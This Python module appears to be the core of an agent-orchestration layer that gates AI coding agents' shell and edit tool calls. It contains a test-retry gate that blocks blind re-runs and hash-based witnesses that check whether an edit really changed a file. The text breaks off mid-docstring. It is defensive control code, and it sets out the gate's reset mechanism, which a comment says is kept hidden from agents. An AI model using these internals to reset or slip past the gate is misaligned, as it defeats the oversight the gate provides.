"""Agent-agnostic orchestration layer — core logic for tool gating, safety, and context.

This module contains the decision logic that applies to ALL agents (Claude Code,
Codex, DeepSeek, generic CLI). Agent-specific adapters (claude_hook.py, etc.)
map their host's event format to these functions.

The orchestrator does NOT know about hook payload formats, event names, or
host-specific response structures. It returns simple decisions that adapters
translate into host-native responses.
"""

from __future__ import annotations

import contextvars
from dataclasses import dataclass
from pathlib import Path
from typing import Any

from .runtime_service import RuntimeService

# #1223 / r0b2: the ONE bash_gate_decision row per Bash/ai_run verdict is
# written by ``AgentOrchestrator.check_tool`` after the cascade returns. The
# cascade only NOTES the session it resolved and the detailed reason a site
# chose; this per-call slot carries them out. A ContextVar, so concurrent
# check_tool calls on other threads never share a slot.
_BASH_DECISION_CTX: contextvars.ContextVar[dict[str, Any] | None] = contextvars.ContextVar(
    "aidocs_bash_decision_ctx", default=None
)
_SHELL_GATE_TOOLS = frozenset({"bash", "ai_run"})


def _shell_gate_tool(tool_name: str) -> bool:
    name = str(tool_name or "").strip().lower()
    for prefix in ("mcp__aidocs__", "mcp__"):
        if name.startswith(prefix):
            name = name[len(prefix) :]
            break
    return name in _SHELL_GATE_TOOLS


def _note_bash_session(session_id: str) -> None:
    ctx = _BASH_DECISION_CTX.get()
    if ctx is not None and session_id:
        ctx["session_id"] = session_id

# Flags whose VALUE is inert, non-path data for every command that takes them
# (templates, titles, prose bodies, HTTP header/verb/UA). Only LONG spellings:
# short flags mean different things per command (`patch -d DIR`, `cp -t DIR`,
# `python -c CODE`), so none is provably inert. Deliberately ABSENT (r0b,
# blast-radius-ax): execution-bearing `-c`/`-e` (inline scripts ARE code),
# path-bearing `-F`/`--file`/`--body-file`, and curl's `--data*` family
# (`@path` reads a file). git `-m`/`--message` is handled by the shared
# git-segment-scoped projection, not by this list (`python -m` is execution).
# Even for these flags only a PROVEN-LITERAL value word is masked: a
# double-quoted/unquoted chunk carrying `$`/backtick expands before the
# command sees it and stays visible.
_DATA_FLAGS_BY_COMMAND: dict[str, tuple[str, ...]] = {
    # SUBCOMMAND-SCOPED (r0b, blast-radius-ax round 3). `git`, `gh` and `glab`
    # are EXTENSIBLE: they dispatch external subcommands, aliases and
    # extensions that hand argv to another program, so `git <ext> --format` /
    # `gh extension exec … --body` carry whatever that program says — possibly
    # a real path. Scoping to the BASE COMMAND was therefore never a security
    # proof. Each key below names a PROVEN BUILTIN subcommand; an unknown /
    # alias / extension subcommand matches no key and masks NOTHING.
    #
    # git: `--pretty` / `--format` are output TEMPLATES on these builtins.
    "git log": ("--pretty", "--format"),
    "git show": ("--pretty", "--format"),
    "git for-each-ref": ("--format",),
    "git branch": ("--format",),
    "git tag": ("--format",),
    # gh / glab: prose fields of the create/edit builtins. `--body-file` is
    # deliberately absent — it names a path.
    "gh pr create": ("--body", "--title"),
    "gh pr edit": ("--body", "--title"),
    "gh issue create": ("--body", "--title"),
    "gh issue edit": ("--body", "--title"),
    "gh release create": ("--notes", "--title"),
    "gh repo create": ("--description",),
    "glab mr create": ("--body", "--title", "--description"),
    "glab mr update": ("--body", "--title", "--description"),
    "glab issue create": ("--body", "--title", "--description"),
    "glab issue update": ("--body", "--title", "--description"),
    # curl / wget stay BINARY-GLOBAL: they dispatch no subcommands, so the
    # HTTP verb and the UA string mean the same thing for every invocation.
    # `--header` is GONE (r0b): curl documents `-H/--header <header/@file>`
    # and `@filename` reads the headers FROM A FILE, so the flag is
    # path-bearing. The `--data*` family is absent for the same reason.
    "curl": ("--request", "--user-agent"),
    "wget": ("--user-agent",),
}


def _strip_bash_quoted_regions(cmd: str) -> str:
    """The INFRASTRUCTURE-PROTECTION projection of a shell command.

    Thin delegate to the shared shell semantic projection
    (`shell_data_windows.mask_infrastructure_data_windows`) — there is ONE
    heredoc / data-window authority, not a second bespoke parser here. It
    blanks (same length) only PROVEN data windows: literal git message
    values, complete quote-delimited heredoc bodies fed to a proven inert
    reader (plus the Beat-7 ``git commit -m "$(cat <<'EOF' …)"`` form), and
    literal values of the SUBCOMMAND-SCOPED inert flags above (a flag mask
    applies only inside the proven builtin subcommand that parses it — an
    unknown git/gh/glab alias or extension masks nothing). Interpreter heredocs,
    ``-c``/
    ``-e`` scripts, path-valued flags and expansion-bearing values stay
    visible. Any parse uncertainty or error returns the RAW command: a
    masking parser may fail stricter, never looser.
    """
    try:
        from .shell_data_windows import mask_infrastructure_data_windows

        return mask_infrastructure_data_windows(cmd, _DATA_FLAGS_BY_COMMAND)
    except Exception:
        return cmd


# ── Test-retry gate ──────────────────────────────────────────────────
# Agents, when a test fails, fall into "re-run pytest hoping it changes"
# loops. The test-driven-validation skill says: re-running identical
# verification without addressing the failure yields nothing. This gate
# detects repeated test-runner bash invocations against the same targets
# and escalates: nudge → stern warning → block. The messages name the
# fix (diagnose and address the failure), never the reset mechanism —
# agents must learn through action, not by reading the gate's internals.

_TEST_RUNNER_BASES: frozenset[str] = frozenset(
    {
        "pytest",
        "jest",
        "vitest",
        "mocha",
        "karma",
        "nose",
        "nose2",
        "tox",
        "behave",
        "rspec",
        "phpunit",
    },
)

# Subcommand-form runners: base + first arg must match to qualify.
# `npm test` → yes. `npm run build` → no.
_TEST_RUNNER_SUBCOMMANDS: dict[str, frozenset[str]] = {
    "npm": frozenset({"test", "t"}),
    "pnpm": frozenset({"test", "t"}),
    "yarn": frozenset({"test"}),
    "bun": frozenset({"test"}),
    "cargo": frozenset({"test"}),
    "go": frozenset({"test"}),
    "dotnet": frozenset({"test"}),
    "uv": frozenset({"run"}),  # refined below by requiring pytest in the tail
    "mvn": frozenset({"test"}),
    "gradle": frozenset({"test"}),
    "make": frozenset({"test", "check"}),
}

# Edit tools that reset the test-retry counter. Both AIDOCS indexed and
# raw host tools count — if the agent bypasses managed mode the gate
# still resets correctly from the raw tool path.
_TEST_RETRY_EDIT_TOOLS: frozenset[str] = frozenset(
    {
        "ai_str_replace",
        "ai_edit_lines",
        "ai_insert_lines",
        "ai_batch_edit",
        "ai_create_file",
        "ai_slop",
        # #1039 S4: the UNIFIED edit surfaces. `ai_replace` (design rule,
        # 2026-05-01) is THE primary edit tool and was never in this list, so
        # an agent that fixed a fixture through it was told its third run
        # "repeated without resolution" — the gate had not seen the edit.
        "ai_replace",
        "ai_delete",
        "ai_deslop_apply",
        "ai_file",
        "Edit",
        "Write",
        "MultiEdit",
        "NotebookEdit",
    },
)


def record_test_retry_unlock(
    hub: Any,
    project_root: Path,
    session_id: str,
    *,
    reason: str = "ai_failures:fixed",
    lane_id: str = "",
) -> None:
    """Unlock ONE rerun window for the session's test-retry counter (#1039 S4).

    The counter resets on an edit; this is the OTHER door — the agent's
    explicit ``ai_failures(mode='fixed'|'autoclear')`` claim that the failure
    is resolved. A fix made outside the edit tools (a generated fixture, a
    data file, a dependency) still opens the door. Same marker the edit path
    writes (``test_retry_reset``, scoped to session + lane, payload shape
    identical so ``_count_test_invocations_since_reset`` matches it); the
    claim's provenance rides on ``target_entity``. It grants the same two-run
    budget an edit grants — never a standing bypass.
    """
    from .tool_call_log import record as _log_record

    try:
        _log_record(
            hub,
            project_root,
            phase="test_retry_reset",
            name=None,
            payload={"lane_id": lane_id or ""},
            session_id=session_id or None,
            source="orchestrator",
            action_kind="gate_marker",
            target_entity=reason,
        )
    except Exception:
        pass


def authenticated_actor_lane(project_root: Path | str) -> str:
    """The LANE axis of every test-retry identity: the retry counter, the reset
    marker, and a native/MCP edit witness (r0b on 6f90729b7).

    Sourced from the caller's AUTHENTICATED identity
    (``task_actor_identity.resolve_task_actor``: spawn env stamp
    AIDOCS_EXPERT_LANE_ID / subagent principal / #217 registry / #457
    derivation), NEVER from ``query_gate.current_lane_id`` — that column is
    SESSION-SHARED routing state which a sibling lane's session_connect clobbers
    between one invocation's separate hook moments (PreToolUse, allow->deny
    abort, PostToolUse[Failure]). Each hook subprocess of one invocation
    inherits the same worker env, so this answer is stable across them.
    Non-worker/conductor -> "". Unresolvable -> "" (never a guess)."""
    try:
        from .task_actor_identity import resolve_task_actor

        _actor, lane_id, is_worker = resolve_task_actor(project_root)
        return str(lane_id or "").strip() if is_worker else ""
    except Exception:
        return ""


def _bare_tool_name(tool_name: object) -> str:
    """'mcp__aidocs__ai_replace' -> 'ai_replace'; unprefixed names unchanged."""
    name = str(tool_name or "").strip()
    if name.lower().startswith("mcp__") and "__" in name[5:]:
        return name.rsplit("__", 1)[-1]
    return name


def _test_output_passed(output: str) -> bool:
    """True only when the LAST pytest summary line reports passes and no
    failure/error. Absent a summary line the outcome is unknown -> False."""
    import re as _re

    summary = _re.compile(r"\b\d+ (passed|failed|errors?|xfailed|xpassed|skipped|deselected)\b")
    for line in reversed((output or "").splitlines()):
        if not summary.search(line):
            continue
        low = line.lower()
        if " failed" in low or " error" in low:
            return False
        return " passed" in low
    return False


def record_test_run_outcome(
    hub: Any,
    project_root: Path,
    session_id: str,
    command: str,
    output: str,
    *,
    lane_id: str = "",
) -> bool:
    """PostToolUse door: a verification that PASSED resolved its signal, so the
    next run of it is a fresh verification, not a blind retry. Writes the same
    reset marker an edit writes. Returns True when the unlock was recorded."""
    if not _is_test_runner_invocation(command or ""):
        return False
    if not _test_output_passed(output or ""):
        return False
    record_test_retry_unlock(
        hub, project_root, session_id, reason="test_run:passed", lane_id=lane_id
    )
    return True


def _edit_response_succeeded(tool_response: object, tool_name: str = "") -> bool:
    """Response-side precondition: a proven success that is neither a dry run
    nor an explicit zero-delta, per the ONE shared classifier. Not sufficient to
    unlock on its own - see edit_mutation_witnessed."""
    from .tool_response_classifier import edit_unlocks

    return edit_unlocks(tool_response, tool_name)


# ── Mutation witness (r0b on d90e803db, 43e75aa62) ───────────────────────────
# A successful edit is not a change: str_replace(old == new), an identical
# anchor/lines/symbol body, an all-unchanged batch all report ok:true and write
# the same bytes. The retry budget may only reset when THIS invocation's target
# bytes changed.
#
# INVOCATION-CORRELATED. PreToolUse snapshots the sha256 of every path the call
# names as `edit_preimage` rows carrying the host's tool_use_id and the lane.
# PostToolUse (record_edit_outcome) looks up exactly that invocation's rows -
# never "latest for the path" - hashes the paths again, records an
# `edit_postimage` row, and credits the call only when:
#   * pre != post for some path, AND
#   * no OTHER invocation (any session/lane) COMPLETED (edit_postimage) on that
#     path inside this call's window (between its preimage and postimage rows).
#     If one did, the bytes may be that call's work, not ours -> fail closed.
# No tool_use_id, no preimage for it, or equal hashes -> no unlock.
# Accepted residual: a mutation by a process AIDOCS does not observe (an editor,
# a script) inside the window is indistinguishable from this call's write.
_EDIT_PATH_KEYS = (
    "path",
    "file_path",
    "filePath",
    "notebook_path",
    "new_path",
    "dst",
    "destination",
    "target_path",
)
_ABSENT_SHA = "<absent>"


def _current_invocation_id() -> str:
    """The barrier's id for the tool call this code is running inside, or ''."""
    try:
        from .branch_transition_barrier import current_tool_invocation_id

        return str(current_tool_invocation_id() or "")
    except Exception:
        return ""


def _restore_destination(hub: Any, project_root: Path, trash_id: str) -> str:
    """ai_delete/ai_file restore without an explicit path: the destination the
    restore itself will use - the audited `file_deleted` event for trash_id."""
    try:
        from .file_delete_service import FileDeleteService

        # ONE authority: the same lookup the restore itself uses.
        return str(
            FileDeleteService(hub)._find_delete_event_by_trash_id(
                Path(project_root).resolve(), trash_id
            )
            or ""
        )
    except Exception:
        return ""


def _edit_target_paths(tool_input: object, hub: Any = None, project_root: Path | None = None) -> list[str]:
    if not isinstance(tool_input, dict):
        return []
    found: list[str] = []
    items: list[dict] = [tool_input]
    edits = tool_input.get("edits")
    if isinstance(edits, list):
        items.extend(e for e in edits if isinstance(e, dict))
    for item in items:
        for k in _EDIT_PATH_KEYS:
            v = item.get(k)
            if isinstance(v, str) and v.strip() and v.strip() not in found:
                found.append(v.strip())
    trash_id = tool_input.get("trash_id")
    if not found and isinstance(trash_id, str) and trash_id.strip() and project_root is not None:
        dest = _restore_destination(hub, project_root, trash_id.strip())
        if dest:
            found.append(dest)
    return found


def _edit_real_path(project_root: Path, raw: str) -> str:
    """Absolute path with its REAL case preserved (it is what gets hashed)."""
    import os

    p = Path(raw)
    full = p if p.is_absolute() else Path(project_root) / p
    return os.path.abspath(str(full))


def _edit_path_key(project_root: Path, raw: str) -> str:
    """Comparison identity. os.path.normcase folds case ONLY where the platform
    filesystem is case-insensitive (Windows); on POSIX it is the identity, so
    CaseFile.py and casefile.py stay different paths (r0b 385c21a5)."""
    import os

    return os.path.normcase(_edit_real_path(project_root, raw)).replace("\\", "/")


def _file_sha(real_path: str) -> str:
    import hashlib

    try:
        return hashlib.sha256(Path(real_path).read_bytes()).hexdigest()
    except FileNotFoundError:
        return _ABSENT_SHA
    except Exception:
        return ""


def record_edit_preimage(
    hub: Any,
    project_root: Path,
    session_id: str,
    tool_name: str,
    tool_input: object,
    *,
    tool_use_id: str = "",
    lane_id: str = "",
    host_session_id: str = "",
) -> int:
    """PreToolUse: snapshot the byte hash of every path this invocation names.
    Requires the host tool_use_id (no id -> nothing recorded, no unlock later)."""
    if not session_id or not tool_use_id or _bare_tool_name(tool_name) not in _TEST_RETRY_EDIT_TOOLS:
        return 0
    n = 0
    for raw in _edit_target_paths(tool_input, hub, project_root):
        real = _edit_real_path(project_root, raw)
        sha = _file_sha(real)
        if not sha:
            continue
        try:
            hub.execution.record_event(
                project_root,
                event_kind="edit_preimage",
                source_kind="pre_tool_use",
                session_id=session_id,
                capability_name=_bare_tool_name(tool_name),
                action_kind="edit",
                target_entity=_edit_path_key(project_root, raw),
                status="observed",
                payload={
                    "tool_use_id": tool_use_id,
                    "lane_id": lane_id or "",
                    "real_path": real,
                    "sha": sha,
                    # Needed to ask the lease authority about THIS invocation:
                    # the native lease id is keyed by (host_session_id,
                    # tool_use_id) and the tool name decides which lease it is.
                    "host_session_id": host_session_id or "",
                    "tool_name": str(tool_name or ""),
                    # The barrier's tool-invocation id when this mint happens
                    # INSIDE a tool call (mcp_tool:/mcp_worker: leases carry the
                    # same id). '' from a host hook process or the outer-gate
                    # dispatch, where no tool_call_lease is in scope — those
                    # fall back to the conservative rule.
                    "invocation_id": _current_invocation_id(),
                },
            )
            n += 1
        except Exception:
            pass
    return n


# ── EXACT invocation identity (r0b on 2901ee338) ─────────────────────────────
# A witness is named by (session, lane, tool_use_id, host_session_id). A NATIVE
# tool_use_id is host/session-scoped: two host sessions bound to the SAME managed
# session and lane may legitimately reuse it, so (session, lane, tool_use_id)
# names nothing for a native call. An IN-PROCESS witness ("mcp:" id minted by
# open_mcp_edit_witness from a fresh uuid) carries no host axis — its id is
# globally unique by construction, so its host_session_id is legitimately ''.
#
# FAIL CLOSED: a NATIVE witness without host_session_id is identity-incomplete.
# It is still minted (it must keep blocking others: its bytes are real), but
# nothing may ever consume, credit, close or dispose it by the partial tuple -
# edit_invocation_mutated and abort_edit_witness refuse it, and
# _invocation_may_still_write keeps it blocking. Rows written before this change
# (native preimage with no host, postimage/disposal with no pre_rowid) fall
# under the same rule: never matched, never waived.
#
# Every postimage and every disposition persists the EXACT pre_rowid it closes,
# so closure and delayed-bookkeeping lookups follow that link and never
# "recover the latest matching preimage".


def _is_in_process_id(tool_use_id: str) -> bool:
    return str(tool_use_id or "").startswith("mcp:")


def _identity_complete(tool_use_id: str, host_session_id: str) -> bool:
    if not tool_use_id:
        return False
    if _is_in_process_id(tool_use_id):
        return True
    return bool(host_session_id)


def abort_edit_witness(
    hub: Any,
    project_root: Path,
    session_id: str,
    tool_use_id: str,
    lane_id: str = "",
    *,
    host_session_id: str = "",
    reason: str = "not_admitted",
) -> int:
    """Close this exact (session, lane, tool_use_id, host_session_id) witness
    because the call will NOT run — a pre-execution authority after the gate's
    allow refused it.

    Recorded as an explicit disposition (never a silent delete), same row shape
    as an expiry. Returns how many preimages were disposed of. Identity-
    incomplete native call (no host_session_id) -> disposes NOTHING (0): the
    partial tuple could name another host's live witness (r0b on 2901ee338).
    """
    # EXPLICIT SYNCHRONOUS DISPOSAL, not terminal evidence (r0b on c3dbec75a):
    # allow->deny means the tool never ran, so the exact preimages are disposed
    # here and now. No synthetic host-native receipt is minted.
    if not session_id or not _identity_complete(tool_use_id, host_session_id):
        return 0
    n = 0
    for pre_rowid, key, _real, _sha in _invocation_preimages(
        hub, project_root, session_id, tool_use_id, lane_id, host_session_id=host_session_id
    ):
        _dispose_stale_preimage(
            hub,
            project_root,
            key=key,
            session_id=session_id,
            lane_id=lane_id,
            tool_use_id=tool_use_id,
            host_session_id=host_session_id,
            pre_rowid=pre_rowid,
            reason=reason,
            age_seconds=None,
        )
        n += 1
    return n


def _invocation_preimages(
    hub: Any,
    project_root: Path,
    session_id: str,
    tool_use_id: str,
    lane_id: str,
    *,
    host_session_id: str = "",
) -> list[tuple[int, str, str, str]]:
    """(rowid, key, real_path, sha) for exactly this invocation's preimages.
    FULL identity incl. host_session_id; identity-incomplete native -> []."""
    import json as _json

    if not _identity_complete(tool_use_id, host_session_id):
        return []
    out: list[tuple[int, str, str, str]] = []
    try:
        hub.execution.init_db(project_root)
        with hub.execution.connect(project_root) as conn:
            rows = conn.execute(
                "SELECT rowid, target_entity, payload_json FROM execution_events "
                "WHERE event_kind = 'edit_preimage' AND session_id = ? "
                "AND json_extract(payload_json, '$.tool_use_id') = ? "
                "AND COALESCE(json_extract(payload_json, '$.lane_id'), '') = ? "
                "AND COALESCE(json_extract(payload_json, '$.host_session_id'), '') = ? "
                "ORDER BY rowid ASC",
                (session_id, tool_use_id, lane_id or "", host_session_id or ""),
            ).fetchall()
        seen: set[str] = set()
        for r in rows:
            key = str(r[1] or "")
            if not key or key in seen:
                continue
            seen.add(key)
            p = _json.loads(r[2] or "{}") or {}
            out.append((int(r[0]), key, str(p.get("real_path") or ""), str(p.get("sha") or "")))
    except Exception:
        return []
    return out


def _record_postimage(
    hub: Any,
    project_root: Path,
    session_id: str,
    tool_use_id: str,
    lane_id: str,
    key: str,
    sha: str,
    *,
    host_session_id: str = "",
    pre_rowid: int = 0,
) -> int:
    """Persist this invocation's postimage, linked to the EXACT preimage row it
    closes (pre_rowid). Returns the new row's rowid, 0 on failure / no link."""
    if not pre_rowid:
        return 0
    try:
        hub.execution.record_event(
            project_root,
            event_kind="edit_postimage",
            source_kind="post_tool_use",
            session_id=session_id,
            action_kind="edit",
            target_entity=key,
            status="observed",
            payload={
                "tool_use_id": tool_use_id,
                "lane_id": lane_id or "",
                "host_session_id": host_session_id or "",
                "pre_rowid": int(pre_rowid),
                "sha": sha,
            },
        )
        with hub.execution.connect(project_root) as conn:
            # EXACT link (r0b on 2901ee338): the postimage names the preimage
            # row it closes; no (session, lane, tool_use_id) recovery.
            row = conn.execute(
                "SELECT MAX(rowid) FROM execution_events WHERE event_kind = 'edit_postimage' "
                "AND target_entity = ? "
                "AND json_extract(payload_json, '$.pre_rowid') = ?",
                (key, int(pre_rowid)),
            ).fetchone()
        return int(row[0]) if row and row[0] is not None else 0
    except Exception:
        return 0


# Recorded as ``ttl_seconds`` on an explicit ``edit_preimage_expired`` row for
# the IN-PROCESS witness path only. It is NOT a quiescence rule: age proves
# nothing about whether an invocation can still write (r0b on 1444c6ec7). A
# HOST-NATIVE witness is retired ONLY by positive terminal evidence for its
# exact native invocation — an ordinary PostToolUse (success OR failure), a
# PostToolUseFailure receipt, or an explicit allow->deny abort of its exact
# pre_rowid. A native witness whose completion was lost KEEPS BLOCKING that
# path; no clock and no lease disappearance ever releases it.
_EDIT_PREIMAGE_TTL_SECONDS = 15 * 60


def _event_age_seconds(hub: Any, observed_at: str) -> float | None:
    """Age measured on the STORE's clock (the same one that stamped the row),
    so the answer stays consistent wherever that clock comes from."""
    from datetime import datetime, timezone

    def _parse(text: object) -> Any:
        try:
            return datetime.strptime(str(text), "%Y-%m-%dT%H:%M:%SZ").replace(tzinfo=timezone.utc)
        except Exception:
            return None

    then = _parse(observed_at)
    if then is None:
        return None
    now = None
    try:
        stamp = getattr(hub.execution, "_timestamp", None)
        if callable(stamp):
            now = _parse(stamp())
    except Exception:
        now = None
    if now is None:
        now = datetime.now(timezone.utc)
    return (now - then).total_seconds()


def _dispose_stale_preimage(
    hub: Any,
    project_root: Path,
    *,
    key: str,
    session_id: str,
    lane_id: str,
    tool_use_id: str,
    host_session_id: str = "",
    pre_rowid: int,
    reason: str,
    age_seconds: float | None,
) -> None:
    """Record an explicit disposition for an abandoned preimage.

    Evidence is never deleted: the preimage row stays and an
    ``edit_preimage_expired`` row is written beside it naming the identity, the
    reason and the age. The overlap check treats a disposed preimage as closed.
    """
    try:
        with hub.execution.connect(project_root) as conn:
            seen = conn.execute(
                "SELECT 1 FROM execution_events WHERE event_kind = 'edit_preimage_expired' "
                "AND target_entity = ? "
                "AND COALESCE(json_extract(payload_json, '$.pre_rowid'), -1) = ? LIMIT 1",
                (key, int(pre_rowid)),
            ).fetchone()
        if seen is not None:
            return
        hub.execution.record_event(
            project_root,
            event_kind="edit_preimage_expired",
            source_kind="test_retry_witness",
            session_id=session_id or None,
            action_kind="edit",
            target_entity=key,
            status="expired",
            payload={
                "tool_use_id": tool_use_id,
                "lane_id": lane_id or "",
                "host_session_id": host_session_id or "",
                "pre_rowid": int(pre_rowid),
                "reason": reason,
                "age_seconds": None if age_seconds is None else round(age_seconds, 1),
                "ttl_seconds": _EDIT_PREIMAGE_TTL_SECONDS,
            },
        )
    except Exception:
        pass


# NO LIVENESS RUNG (r0b on da2458265). The first cut inferred "that lane is
# finished" from query_gate.current_lane_id — but that column is SESSION-SHARED
# ROUTING STATE, not ownership: concurrent lane workers share a session and each
# session_connect(lane_id=...) clobbers it (tests/security/
# test_worker_lane_env_isolation.py, test_war5_identity_consumers.py), so a
# still-running worker would have been declared closed and its overlap dropped.
#
# AGE IS NOT QUIESCENCE EITHER (r0b on 1444c6ec7): a live invocation stalled
# past any wall-clock bound can still write. So an open preimage BLOCKS only
# while the project's own mutation-lease authority says that invocation could
# still write, and is disposed of only when that authority says it could not:
#
#   * branch_transition_barrier.live_mutation_leases() is the authority. Those
#     rows are heartbeat-RENEWED while a mutation runs (mutation_lease,
#     MUTATION_TTL_S) and reaped by pid liveness (_is_stale -> holder_state), so
#     a long-running edit keeps its lease and keeps blocking.
#   * A host-native edit (Edit/Write/...) holds a lease keyed deterministically
#     by (host_session_id, tool_use_id) — native_lease_id — registered before
#     PreToolUse returns allow and released on PostToolUse/PostToolUseFailure.
#     Present -> may still write. Gone -> PROVES NOTHING: a native lease has
#     no pid and no heartbeat, so absence/TTL is not quiescence. A native
#     witness is retired ONLY by a terminal receipt for its exact invocation
#     (PostToolUse of any status, PostToolUseFailure, or an allow->deny abort
#     of its exact pre_rowid); without one it keeps blocking.
#   * An in-process AIDOCS tool call holds tool_call_lease for the whole call
#     ("mcp_tool:" owner). Any such live lease keeps in-process witnesses
#     blocking, because one of them may be this invocation.
#   * A just-minted witness gets a short grace: the mint happens microseconds
#     before the lease is registered, and that race must not read as "never ran".
#   * If the lease store cannot answer, NOTHING is disposed — the path stays
#     blocked. Unknown is never permission.
#
# A NATIVE invocation minted but never executed (a later pre-execution
# authority refused it after the gate's allow) is closed by that refusal's
# explicit abort of its exact pre_rowid — not by the absence of a lease. The
# abort's identity (session, lane, tool_use_id, host session) must be sourced
# exactly as the mint's, lane from the caller's authenticated identity
# (LifecycleService._witness_actor_lane), or it disposes nothing and the
# witness blocks indefinitely.
_WITNESS_LEASE_GRACE_SECONDS = 10.0


class _LeaseView:
    """What the mutation-lease authority currently says."""

    __slots__ = ("lease_ids", "invocation_ids", "in_process_live", "answered")

    def __init__(self, lease_ids=(), invocation_ids=(), in_process_live=False, answered=True):
        self.lease_ids = set(lease_ids)
        self.invocation_ids = set(invocation_ids)
        self.in_process_live = bool(in_process_live)
        self.answered = bool(answered)


def _live_lease_view(project_root: Path) -> _LeaseView:
    try:
        from .branch_transition_barrier import lease_invocation_id, live_mutation_leases

        rows = live_mutation_leases(project_root) or []
    except Exception:
        return _LeaseView(answered=False)
    view = _LeaseView()
    for r in rows:
        try:
            owner = str(r.get("owner") or "")
            view.lease_ids.add(str(r.get("lease_id") or ""))
            inv = lease_invocation_id(owner)
            if inv:
                view.invocation_ids.add(inv)
            if "mcp_tool:" in owner:
                view.in_process_live = True
        except Exception:
            continue
    return view


def native_invocation_key(host_session_id: str, tool_use_id: str, tool_name: str) -> str:
    """The canonical native-invocation identity: the same key the native lease
    uses. ``native_lease_id``'s basis is the tool_use_id when present (input is
    only folded in when the host gives no id), so a hook-path witness — which
    always has one — needs no tool_input."""
    try:
        from .branch_transition_barrier import native_lease_id

        if not (host_session_id and tool_use_id):
            return ""
        return native_lease_id(host_session_id, tool_use_id, tool_name, None)
    except Exception:
        return ""


def record_edit_terminal(
    hub: Any,
    project_root: Path,
    session_id: str,
    tool_use_id: str,
    lane_id: str = "",
    *,
    host_session_id: str = "",
    tool_name: str = "",
    reason: str = "post_tool_use",
) -> bool:
    """POSITIVE terminal evidence that this invocation is over (r0b on
    7744a5583): a matched PostToolUse / PostToolUseFailure. (An allow->deny
    abort is NOT recorded here - abort_edit_witness disposes the exact
    preimages directly.) A receipt proves only "cannot write after this row";
    readers must compare its rowid against their window. A native witness is retired ONLY on such a receipt - a
    native lease that merely vanished by TTL proves nothing, because those rows
    carry no pid and no heartbeat.

    Returns True ONLY when a receipt keyed by the EXACT native invocation
    identity was persisted. Identity-incomplete (no host_session_id or no
    tool_use_id) -> writes NOTHING, returns False: a receipt without the host
    axis could only be matched by the bare tool_use_id, which is
    host/session-scoped and so identifies nothing (r0b on 161f1e621). Any store
    exception -> False. Never raises."""
    native_key = native_invocation_key(host_session_id, tool_use_id, tool_name)
    if not native_key:
        return False
    try:
        hub.execution.record_event(
            project_root,
            event_kind="edit_invocation_terminal",
            source_kind="test_retry_witness",
            session_id=session_id or None,
            action_kind="edit",
            target_entity=native_key,
            status="terminal",
            payload={
                "tool_use_id": tool_use_id,
                "lane_id": lane_id or "",
                "host_session_id": host_session_id or "",
                "tool_name": tool_name or "",
                "reason": reason,
            },
        )
    except Exception:
        return False
    return True


def _terminal_receipt_rowid(
    hub: Any, project_root: Path, *, native_key: str, other_pre_rowid: int
) -> int | None:
    """WHEN did EXACTLY this native invocation become terminal (r0b on c3dbec75a)?

    Returns the rowid of the EARLIEST terminal receipt keyed by ``native_key``
    that lands strictly AFTER this witness's own preimage (``other_pre_rowid``);
    0 when there is none; None when the store cannot answer.

    A receipt proves only "cannot write AFTER this row", so identity alone is
    not enough - the caller compares this rowid against its own window.

    Matches on ``target_entity = native_key`` ONLY - no ``(tool_use_id,
    session_id)`` fallback: tool_use_id is host/session-scoped and a receipt for
    host session B must never retire host session A's witness (r0b on 161f1e621).

    The ``rowid > other_pre_rowid`` bound: a receipt at or before the witness's
    own preimage belongs to an older (or reused) identity and says nothing about
    this invocation. EARLIEST, not latest: the first receipt after the preimage
    is the moment this invocation stopped being able to write. Any later receipt
    for the same key can only come from a reused id; taking MAX would push the
    termination point later than the truth (spurious overlap), and nothing can
    make it earlier than the first real receipt. MIN is the tightest provable
    termination point.

    Empty native_key (identity-incomplete witness) -> 0: no receipt can prove
    such an invocation over, so it keeps blocking."""
    if not native_key:
        return 0
    try:
        with hub.execution.connect(project_root) as conn:
            row = conn.execute(
                "SELECT MIN(rowid) FROM execution_events "
                "WHERE event_kind = 'edit_invocation_terminal' "
                "AND target_entity = ? AND rowid > ?",
                (native_key, int(other_pre_rowid)),
            ).fetchone()
        return int(row[0]) if row and row[0] is not None else 0
    except Exception:
        return None


def _invocation_may_still_write(
    project_root: Path,
    *,
    host_session_id: str,
    tool_use_id: str,
    tool_name: str,
    invocation_id: str = "",
    age_seconds: float | None,
    lease_view: _LeaseView,
    terminal_rowid: int | None = None,
    window_lo_rowid: int = 0,
) -> bool:
    """Can this open invocation still write? Unknown -> True (fail closed).

    EXACT where the evidence allows it: a witness stamped with the barrier's
    tool-invocation id (branch_transition_barrier.current_tool_invocation_id,
    delivered 4738dc5b7) matches only the live lease carrying that same id, so
    two concurrent in-process invocations no longer block each other.
    CONSERVATIVE only where the id is genuinely absent — a witness minted before
    that field existed, or one minted outside a tool call (a host PreToolUse
    hook runs in its own process, and the outer-gate dispatch does not enter
    tool_call_lease) — where any live in-process lease still blocks.
    """
    if not lease_view.answered:
        return True
    if age_seconds is not None and age_seconds < _WITNESS_LEASE_GRACE_SECONDS:
        return True  # mint -> lease registration race
    if invocation_id:
        # In-process (gate dispatch / MCP boundary): the lease carrying the same
        # id IS the invocation. Both leases of one invocation (mcp_tool: and
        # mcp_worker: / gate_dispatch) carry it, and those rows are pid-backed
        # and heartbeat-renewed, so their absence is real evidence.
        return invocation_id in lease_view.invocation_ids
    if tool_use_id and not _is_in_process_id(tool_use_id) and not host_session_id:
        # Identity-incomplete NATIVE witness (r0b on 2901ee338): no exact
        # receipt can ever prove it over, and the in-process lease view says
        # nothing about a host call -> it keeps blocking.
        return True
    if host_session_id and tool_use_id and not tool_use_id.startswith("mcp:"):
        # HOST-NATIVE identity. Native lease rows carry no pid and no heartbeat,
        # so "the lease is gone" may mean released OR merely expired. Only a
        # POSITIVE terminal receipt keyed by this same native identity retires
        # the witness; unknown keeps blocking (r0b on 7744a5583).
        # CHRONOLOGY (r0b on c3dbec75a): a receipt proves only "cannot write
        # after this row". It retires the witness relative to the asking window
        # ONLY when other_pre_rowid < terminal_rowid <= window_lo_rowid (the
        # lower bound is enforced by _terminal_receipt_rowid's SQL). A receipt
        # landing after the window opened means the invocation was live inside
        # it -> may have written -> overlap. None/0 -> keep blocking.
        if not terminal_rowid:
            return True
        return int(terminal_rowid) > int(window_lo_rowid)
    return lease_view.in_process_live


def _terminal_proven_before_window(
    hub: Any,
    project_root: Path,
    conn: Any,
    key: str,
    post_rowid: int,
    lo_rowid: int,
) -> bool:
    """True ONLY when the exact native terminal receipt of the invocation that
